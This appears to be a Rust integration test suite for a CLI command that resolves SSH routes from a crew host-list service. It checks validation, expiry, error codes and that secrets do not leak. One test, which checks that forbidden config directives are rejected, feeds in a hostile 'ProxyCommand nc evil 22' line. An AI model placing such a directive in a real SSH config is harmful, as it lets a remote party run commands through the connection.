use std::fs;
use std::net::TcpListener;
use std::path::PathBuf;
use std::process::{Command, Output};

use nils_test_support::hermetic::{self, HermeticHome};
use nils_test_support::http::{HttpResponse, LoopbackServer};
use pretty_assertions::assert_eq;
use serde_json::{Value, json};
use tempfile::TempDir;

const TOKEN: &str = "tok-s3cret-value";
const FINGERPRINT: &str = "SHA256:nThbg6kXUpJWGl7E1IGOCspRomTxdCARLviKw6E5SY8";
const CONFIG: &str = "\
Host *
    BatchMode yes
    StrictHostKeyChecking yes
    UpdateHostKeys no
    ForwardAgent no
    ConnectTimeout 6

Host web-1
    HostName 192.0.2.10
    User deploy
    HostKeyAlias web-1.crew
    HostKeyAlgorithms ssh-ed25519
";

struct Fixture {
    _root: TempDir,
    home: HermeticHome,
    token_file: PathBuf,
    server: LoopbackServer,
}

/// An RFC 3339 expiry offset from now, so a fixture never depends on a fixed
/// date that will pass.
fn expiry(offset_hours: i64) -> String {
    let ts = jiff::Timestamp::now() + jiff::Span::new().hours(offset_hours);
    ts.strftime("%Y-%m-%dT%H:%M:%SZ").to_string()
}

fn hosts_body(entries: &str, pin: &str) -> String {
    format!(
        r#"{{"schema_version":"crew.ssh-hosts.v1","expires_at":"{}","sources":{{"inventory_pin":"{pin}"}},"hosts":[{entries}]}}"#,
        expiry(1)
    )
}

fn entry(alias: &str, from: &str) -> String {
    entry_with_key(alias, from, "ssh-ed25519", FINGERPRINT)
}

fn entry_with_key(alias: &str, from: &str, key_type: &str, fingerprint: &str) -> String {
    format!(
        r#"{{"name":"{alias}","from":"{from}","host_key":{{"type":"{key_type}","fingerprint":"{fingerprint}"}},"purposes":["exec","shell"]}}"#
    )
}

/// A complete synthetic `crew.ssh-hosts.v1` body.
fn contract_body() -> Value {
    json!({
        "schema_version": "crew.ssh-hosts.v1",
        "ok": true,
        "revision": "sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
        "generated_at": "2026-12-18T00:00:00Z",
        "expires_at": expiry(1).as_str(),
        "sources": {
            "inventory_pin": "abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789"
        },
        "hosts": [{
            "from": "depot",
            "name": "workbench",
            "hostname": "workbench.example.ts.net",
            "user": "agent",
            "port": 22,
            "proxy_jump": null,
            "host_key": {
                "type": "ssh-ed25519",
                "fingerprint": "SHA256:BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB"
            },
            "purposes": ["exec", "shell"],
            "state": "admitted"
        }],
        "git": [{ "from": "depot", "name": "mirror", "purposes": ["git"] }],
        "excluded": [
            { "from": "depot", "name": "laptop", "reason": "personal" },
            { "from": null, "name": "staging", "reason": "unregistered" }
        ]
    })
}

fn config_response(body: &str) -> HttpResponse {
    HttpResponse::new(200, body)
        .with_header("Content-Type", "text/plain; charset=utf-8")
        .with_header("X-Crew-Ssh-Revision", "rev-7")
}

impl Fixture {
    fn new() -> Self {
        let root = tempfile::tempdir().unwrap();
        let token_file = root.path().join("crew-token");
        fs::write(&token_file, format!("{TOKEN}\n")).unwrap();
        let server = LoopbackServer::new().unwrap();
        server.add_route(
            "GET",
            "/v1/ssh/hosts",
            HttpResponse::new(200, hosts_body(&entry("web-1", "agent-a"), "pin-1")),
        );
        server.add_route("GET", "/v1/ssh/config", config_response(CONFIG));
        Self {
            _root: root,
            home: HermeticHome::new(),
            token_file,
            server,
        }
    }

    fn command(&self, url: &str, from: &str) -> Command {
        let mut command = Command::new(env!("CARGO_BIN_EXE_remote-cli"));
        hermetic::apply(&mut command, &self.home, &[]);
        command
            .env("REMOTE_CLI_CREW_URL", url)
            .env("REMOTE_CLI_CREW_FROM", from)
            .env("REMOTE_CLI_CREW_TOKEN_FILE", &self.token_file);
        command
    }

    fn resolve(&self, target: &str) -> Output {
        self.command(&self.server.url(), "agent-a")
            .args(["--format", "json", "crew", "resolve", target])
            .output()
            .unwrap()
    }

    fn assert_no_leaks(&self, output: &Output) {
        let all = format!(
            "{}{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
        // Failures name the item, never its value or the output.
        for (label, secret) in [
            ("token", TOKEN),
            ("crew url", &self.server.url()),
            ("token path", self.token_file.to_str().unwrap()),
            ("config directive HostKeyAlias", "HostKeyAlias"),
            (
                "config directive StrictHostKeyChecking",
                "StrictHostKeyChecking",
            ),
            ("config host address", "192.0.2.10"),
        ] {
            assert!(!all.contains(secret), "output leaked the {label}");
        }
    }
}

fn json(output: &Output) -> Value {
    serde_json::from_slice(&output.stdout).unwrap_or_else(|err| {
        panic!(
            "stdout is not JSON ({err}): {}",
            String::from_utf8_lossy(&output.stdout)
        )
    })
}

fn assert_failure(output: &Output, exit: i32, code: &str) {
    assert_eq!(output.status.code(), Some(exit), "{output:?}");
    let value = json(output);
    assert_eq!(value["schema_version"], "cli.remote-cli.crew-resolve.v1");
    assert_eq!(value["ok"], false);
    assert_eq!(value["error"]["code"], code, "{value}");
}

#[test]
fn resolve_reports_route_and_provenance_without_config_or_url() {
    let fx = Fixture::new();
    let output = fx.resolve("web-1");
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    let value = json(&output);
    assert_eq!(value["schema_version"], "cli.remote-cli.crew-resolve.v1");
    assert_eq!(value["ok"], true);
    assert_eq!(value["data"]["target"], "web-1");
    assert_eq!(value["data"]["alias"], "web-1");
    assert_eq!(value["data"]["from"], "agent-a");
    assert_eq!(value["data"]["inventory_pin"], "pin-1");
    assert_eq!(value["data"]["config_revision"], "rev-7");
    assert_eq!(value["data"]["host_key"], FINGERPRINT);
    assert_eq!(value["data"]["host_key_type"], "ssh-ed25519");
    fx.assert_no_leaks(&output);
}

/// Resolve `target` as `depot` against `hosts` and a config for `workbench`.
/// Returns the output and the fixture, so a test can inspect the requests.
fn resolve_contract(hosts: &Value, target: &str) -> (Output, Fixture) {
    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/hosts",
        HttpResponse::new(200, hosts.to_string()),
    );
    fx.server.add_route(
        "GET",
        "/v1/ssh/config",
        config_response(&CONFIG.replace("web-1", "workbench")),
    );
    let output = fx
        .command(&fx.server.url(), "depot")
        .args(["--format", "json", "crew", "resolve", target])
        .output()
        .unwrap();
    (output, fx)
}

/// Every request went to the host list: nothing was fetched after the list
/// was read.
fn assert_only_hosts_requested(fx: &Fixture) {
    let requests = fx.server.take_requests();
    assert!(
        requests.iter().all(|r| r.path == "/v1/ssh/hosts"),
        "a request followed the host list: {requests:?}"
    );
}

#[test]
fn the_contract_host_list_resolves_a_listed_name() {
    let (output, _fx) = resolve_contract(&contract_body(), "workbench");
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    let value = json(&output);
    assert_eq!(value["data"]["alias"], "workbench");
    assert_eq!(value["data"]["from"], "depot");
    assert_eq!(
        value["data"]["inventory_pin"],
        "abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789"
    );
    assert_eq!(value["data"]["host_key_type"], "ssh-ed25519");
    assert_eq!(
        value["data"]["host_key"],
        "SHA256:BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB"
    );
}

#[test]
fn names_outside_the_contract_host_list_have_no_route() {
    // Unknown, excluded, and git-only names.
    for target in ["nowhere", "laptop", "staging", "mirror"] {
        let (output, _fx) = resolve_contract(&contract_body(), target);
        assert_failure(&output, 65, "crew-no-route");
    }
}

#[test]
fn a_host_list_without_a_required_field_is_invalid() {
    for (parent, field) in [
        ("", "sources"),
        ("/sources", "inventory_pin"),
        ("/hosts/0", "name"),
        ("/hosts/0", "host_key"),
        ("/hosts/0/host_key", "type"),
        ("/hosts/0/host_key", "fingerprint"),
        ("/hosts/0", "purposes"),
    ] {
        let mut body = contract_body();
        body.pointer_mut(parent)
            .and_then(Value::as_object_mut)
            .and_then(|object| object.remove(field))
            .expect("field to remove");
        let (output, _fx) = resolve_contract(&body, "workbench");
        assert_failure(&output, 65, "crew-invalid");
    }
}

#[test]
fn a_host_key_type_that_is_not_a_plain_name_is_invalid() {
    for key_type in ["", "ssh ed25519", "ssh-ed25519\n", "é"] {
        let mut body = contract_body();
        body["hosts"][0]["host_key"]["type"] = json!(key_type);
        let (output, _fx) = resolve_contract(&body, "workbench");
        assert_failure(&output, 65, "crew-invalid");
    }
}

#[test]
fn a_host_list_of_another_schema_version_is_refused() {
    // A wrong version, an empty one, a non-string and a missing one are all
    // refusals: the list does not identify itself as the contract we speak.
    for schema in [
        json!("crew.ssh-hosts.v2"),
        json!(""),
        json!(1),
        json!("crew.ssh-hosts.v1 "),
    ] {
        let mut body = contract_body();
        body["schema_version"] = schema.clone();
        let (output, fx) = resolve_contract(&body, "workbench");
        assert_failure(&output, 65, "crew-schema-unsupported");
        assert_only_hosts_requested(&fx);
    }
    let mut body = contract_body();
    body.as_object_mut()
        .unwrap()
        .remove("schema_version")
        .expect("field to remove");
    let (output, fx) = resolve_contract(&body, "workbench");
    assert_failure(&output, 65, "crew-schema-unsupported");
    assert_only_hosts_requested(&fx);
}

#[test]
fn an_expired_host_list_is_refused_with_its_expiry_and_refresh_note() {
    // The refusal names the expiry time and says the inventory refresh is
    // overdue, so it is not mistaken for a host or key problem.
    let past = expiry(-1);
    let mut body = contract_body();
    body["expires_at"] = json!(past.clone());
    let (output, fx) = resolve_contract(&body, "workbench");
    assert_failure(&output, 65, "crew-list-expired");
    let value = json(&output);
    let message = value["error"]["message"].as_str().unwrap();
    assert!(
        message.contains(&past),
        "refusal does not name the expiry: {message}"
    );
    assert!(
        message.contains("refresh is overdue"),
        "refusal does not say the refresh is overdue: {message}"
    );
    assert_only_hosts_requested(&fx);
}

#[test]
fn a_host_list_without_a_readable_expiry_is_refused() {
    // Missing, unreadable and wrong-typed expiries cannot prove freshness.
    for expires in [json!("not a time"), json!("2026-12-19"), json!(42)] {
        let mut body = contract_body();
        body["expires_at"] = expires.clone();
        let (output, fx) = resolve_contract(&body, "workbench");
        assert_failure(&output, 65, "crew-list-expired");
        assert_only_hosts_requested(&fx);
    }
    let mut body = contract_body();
    body.as_object_mut()
        .unwrap()
        .remove("expires_at")
        .expect("field to remove");
    let (output, fx) = resolve_contract(&body, "workbench");
    assert_failure(&output, 65, "crew-list-expired");
    assert_only_hosts_requested(&fx);
}

#[test]
fn resolve_does_not_check_purposes() {
    // `crew resolve` applies only the schema and expiry checks: a
    // transfer-only entry still resolves.
    let mut body = contract_body();
    body["hosts"][0]["purposes"] = json!(["transfer"]);
    let (output, _fx) = resolve_contract(&body, "workbench");
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    assert_eq!(json(&output)["data"]["alias"], "workbench");
}

#[test]
fn resolve_text_output_names_the_route_without_secrets() {
    let fx = Fixture::new();
    let output = fx
        .command(&fx.server.url(), "agent-a")
        .args(["crew", "resolve", "web-1"])
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    let text = String::from_utf8_lossy(&output.stdout);
    assert!(text.contains("web-1") && text.contains("agent-a") && text.contains("pin-1"));
    assert!(text.contains(&format!(
        "host_key: {FINGERPRINT}\nhost_key_type: ssh-ed25519\n"
    )));
    fx.assert_no_leaks(&output);
}

#[test]
fn requests_carry_bearer_token_and_the_from_selector() {
    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/hosts",
        HttpResponse::new(200, hosts_body(&entry("web-1", "agent-a.1_x"), "pin-1")),
    );
    let output = fx
        .command(&fx.server.url(), "agent-a.1_x")
        .args(["--format", "json", "crew", "resolve", "web-1"])
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(0), "{output:?}");
    let requests = fx.server.take_requests();
    assert_eq!(requests.len(), 2, "{requests:?}");
    for request in &requests {
        assert_eq!(request.method, "GET");
        assert_eq!(
            request.header_value("authorization").as_deref(),
            Some(format!("Bearer {TOKEN}").as_str())
        );
    }
    let config = requests
        .iter()
        .find(|r| r.path == "/v1/ssh/config")
        .expect("config request");
    assert_eq!(config.query.as_deref(), Some("from=agent-a.1_x"));
    fx.assert_no_leaks(&output);
}

#[test]
fn config_400_is_denied() {
    let fx = Fixture::new();
    fx.server
        .add_route("GET", "/v1/ssh/config", HttpResponse::new(400, "denied"));
    let output = fx.resolve("web-1");
    assert_failure(&output, 69, "crew-denied");
    fx.assert_no_leaks(&output);
}

#[test]
fn hosts_400_is_denied() {
    let fx = Fixture::new();
    fx.server
        .add_route("GET", "/v1/ssh/hosts", HttpResponse::new(400, "denied"));
    assert_failure(&fx.resolve("web-1"), 69, "crew-denied");
}

#[test]
fn other_non_2xx_and_redirects_are_errors() {
    for status in [401, 500] {
        let fx = Fixture::new();
        fx.server.add_route(
            "GET",
            "/v1/ssh/config",
            HttpResponse::new(status, "internal detail"),
        );
        let output = fx.resolve("web-1");
        assert_failure(&output, 69, "crew-error");
        assert!(!String::from_utf8_lossy(&output.stdout).contains("internal detail"));
    }
    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/hosts",
        HttpResponse::new(302, "").with_header("Location", "http://127.0.0.1:1/elsewhere"),
    );
    assert_failure(&fx.resolve("web-1"), 69, "crew-error");
}

#[test]
fn closed_port_is_unreachable() {
    let fx = Fixture::new();
    let port = {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.local_addr().unwrap().port()
    };
    let output = fx
        .command(&format!("http://127.0.0.1:{port}"), "agent-a")
        .args(["--format", "json", "crew", "resolve", "web-1"])
        .output()
        .unwrap();
    assert_failure(&output, 69, "crew-unreachable");
    fx.assert_no_leaks(&output);
}

#[test]
fn malformed_responses_are_invalid() {
    let fx = Fixture::new();
    fx.server
        .add_route("GET", "/v1/ssh/hosts", HttpResponse::new(200, "not json"));
    assert_failure(&fx.resolve("web-1"), 65, "crew-invalid");

    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/config",
        HttpResponse::new(200, CONFIG).with_header("X-Crew-Ssh-Revision", "rev-7"),
    );
    // Missing text/plain content type.
    assert_failure(&fx.resolve("web-1"), 65, "crew-invalid");

    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/config",
        HttpResponse::new(200, CONFIG).with_header("Content-Type", "text/plain"),
    );
    // Missing revision header.
    assert_failure(&fx.resolve("web-1"), 65, "crew-invalid");

    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/hosts",
        HttpResponse::new(200, hosts_body(&entry("web-1", "agent-a"), "")),
    );
    // Empty inventory_pin.
    assert_failure(&fx.resolve("web-1"), 65, "crew-invalid");
}

#[test]
fn response_bodies_are_capped_at_256_kib() {
    const CAP: usize = 256 * 1024;
    let padded = |body: &str, len: usize| format!("{body}{}", " ".repeat(len - body.len()));

    // Exactly at the cap is accepted; one byte over is refused.
    let at_cap = padded(&format!("{CONFIG}\n"), CAP);
    let fx = Fixture::new();
    fx.server
        .add_route("GET", "/v1/ssh/config", config_response(&at_cap));
    assert_eq!(fx.resolve("web-1").status.code(), Some(0));

    for route in ["/v1/ssh/config", "/v1/ssh/hosts"] {
        let fx = Fixture::new();
        let body = if route == "/v1/ssh/config" {
            config_response(&padded(&format!("{CONFIG}\n"), CAP + 1))
        } else {
            HttpResponse::new(
                200,
                padded(&hosts_body(&entry("web-1", "agent-a"), "pin-1"), CAP + 1),
            )
        };
        fx.server.add_route("GET", route, body);
        assert_failure(&fx.resolve("web-1"), 65, "crew-invalid");
    }
}

#[test]
fn unknown_or_foreign_targets_have_no_route() {
    let fx = Fixture::new();
    assert_failure(&fx.resolve("db-9"), 65, "crew-no-route");

    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/hosts",
        HttpResponse::new(200, hosts_body(&entry("web-1", "agent-b"), "pin-1")),
    );
    let output = fx.resolve("web-1");
    assert_failure(&output, 65, "crew-no-route");
    // Routing is decided before the config is fetched.
    let requests = fx.server.take_requests();
    assert!(requests.iter().all(|r| r.path == "/v1/ssh/hosts"));
}

#[test]
fn duplicate_entries_are_ambiguous() {
    let fx = Fixture::new();
    let entries = format!(
        "{},{}",
        entry("web-1", "agent-a"),
        entry("web-1", "agent-a")
    );
    fx.server.add_route(
        "GET",
        "/v1/ssh/hosts",
        HttpResponse::new(200, hosts_body(&entries, "pin-1")),
    );
    assert_failure(&fx.resolve("web-1"), 65, "crew-ambiguous-route");
}

#[test]
fn inventory_pin_mismatch_between_responses_is_refused() {
    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/config",
        config_response(CONFIG).with_header("X-Crew-Ssh-Inventory-Pin", "pin-2"),
    );
    assert_failure(&fx.resolve("web-1"), 65, "crew-inventory-mismatch");

    let fx = Fixture::new();
    fx.server.add_route(
        "GET",
        "/v1/ssh/config",
        config_response(CONFIG).with_header("X-Crew-Ssh-Inventory-Pin", "pin-1"),
    );
    assert_eq!(fx.resolve("web-1").status.code(), Some(0));
}

#[test]
fn full_public_key_host_key_is_unsupported() {
    let fx = Fixture::new();
    let entries = entry_with_key(
        "web-1",
        "agent-a",
        "ssh-ed25519",
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA",
    );
    fx.server.add_route(
        "GET",
        "/v1/ssh/hosts",
        HttpResponse::new(200, hosts_body(&entries, "pin-1")),
    );
    assert_failure(&fx.resolve("web-1"), 65, "crew-host-key-unsupported");
}

#[test]
fn forbidden_config_directive_is_rejected_without_echo() {
    let fx = Fixture::new();
    let body = format!("{CONFIG}    ProxyCommand nc evil 22\n");
    fx.server
        .add_route("GET", "/v1/ssh/config", config_response(&body));
    let output = fx.resolve("web-1");
    assert_failure(&output, 65, "crew-config-rejected");
    assert!(!String::from_utf8_lossy(&output.stdout).contains("evil"));
}

#[test]
fn missing_or_invalid_environment_is_refused_before_any_request() {
    let fx = Fixture::new();
    for (name, value) in [
        ("REMOTE_CLI_CREW_URL", None),
        ("REMOTE_CLI_CREW_FROM", None),
        ("REMOTE_CLI_CREW_TOKEN_FILE", None),
        ("REMOTE_CLI_CREW_FROM", Some("")),
        ("REMOTE_CLI_CREW_FROM", Some("bad from")),
        ("REMOTE_CLI_CREW_URL", Some("http://crew.example.invalid")),
        (
            "REMOTE_CLI_CREW_URL",
            Some("https://user:pw@crew.example.invalid"),
        ),
        (
            "REMOTE_CLI_CREW_URL",
            Some("https://crew.example.invalid/?k=v"),
        ),
        ("REMOTE_CLI_CREW_TOKEN_FILE", Some("/nonexistent/token")),
    ] {
        let mut command = fx.command(&fx.server.url(), "agent-a");
        match value {
            Some(value) => command.env(name, value),
            None => command.env_remove(name),
        };
        let output = command
            .args(["--format", "json", "crew", "resolve", "web-1"])
            .output()
            .unwrap();
        assert_failure(&output, 64, "crew-env");
        let all = String::from_utf8_lossy(&output.stdout);
        for leaked in ["user:pw", "k=v", "/nonexistent"] {
            assert!(!all.contains(leaked), "{name}: leaked {leaked}");
        }
    }
    assert!(fx.server.take_requests().is_empty());
}
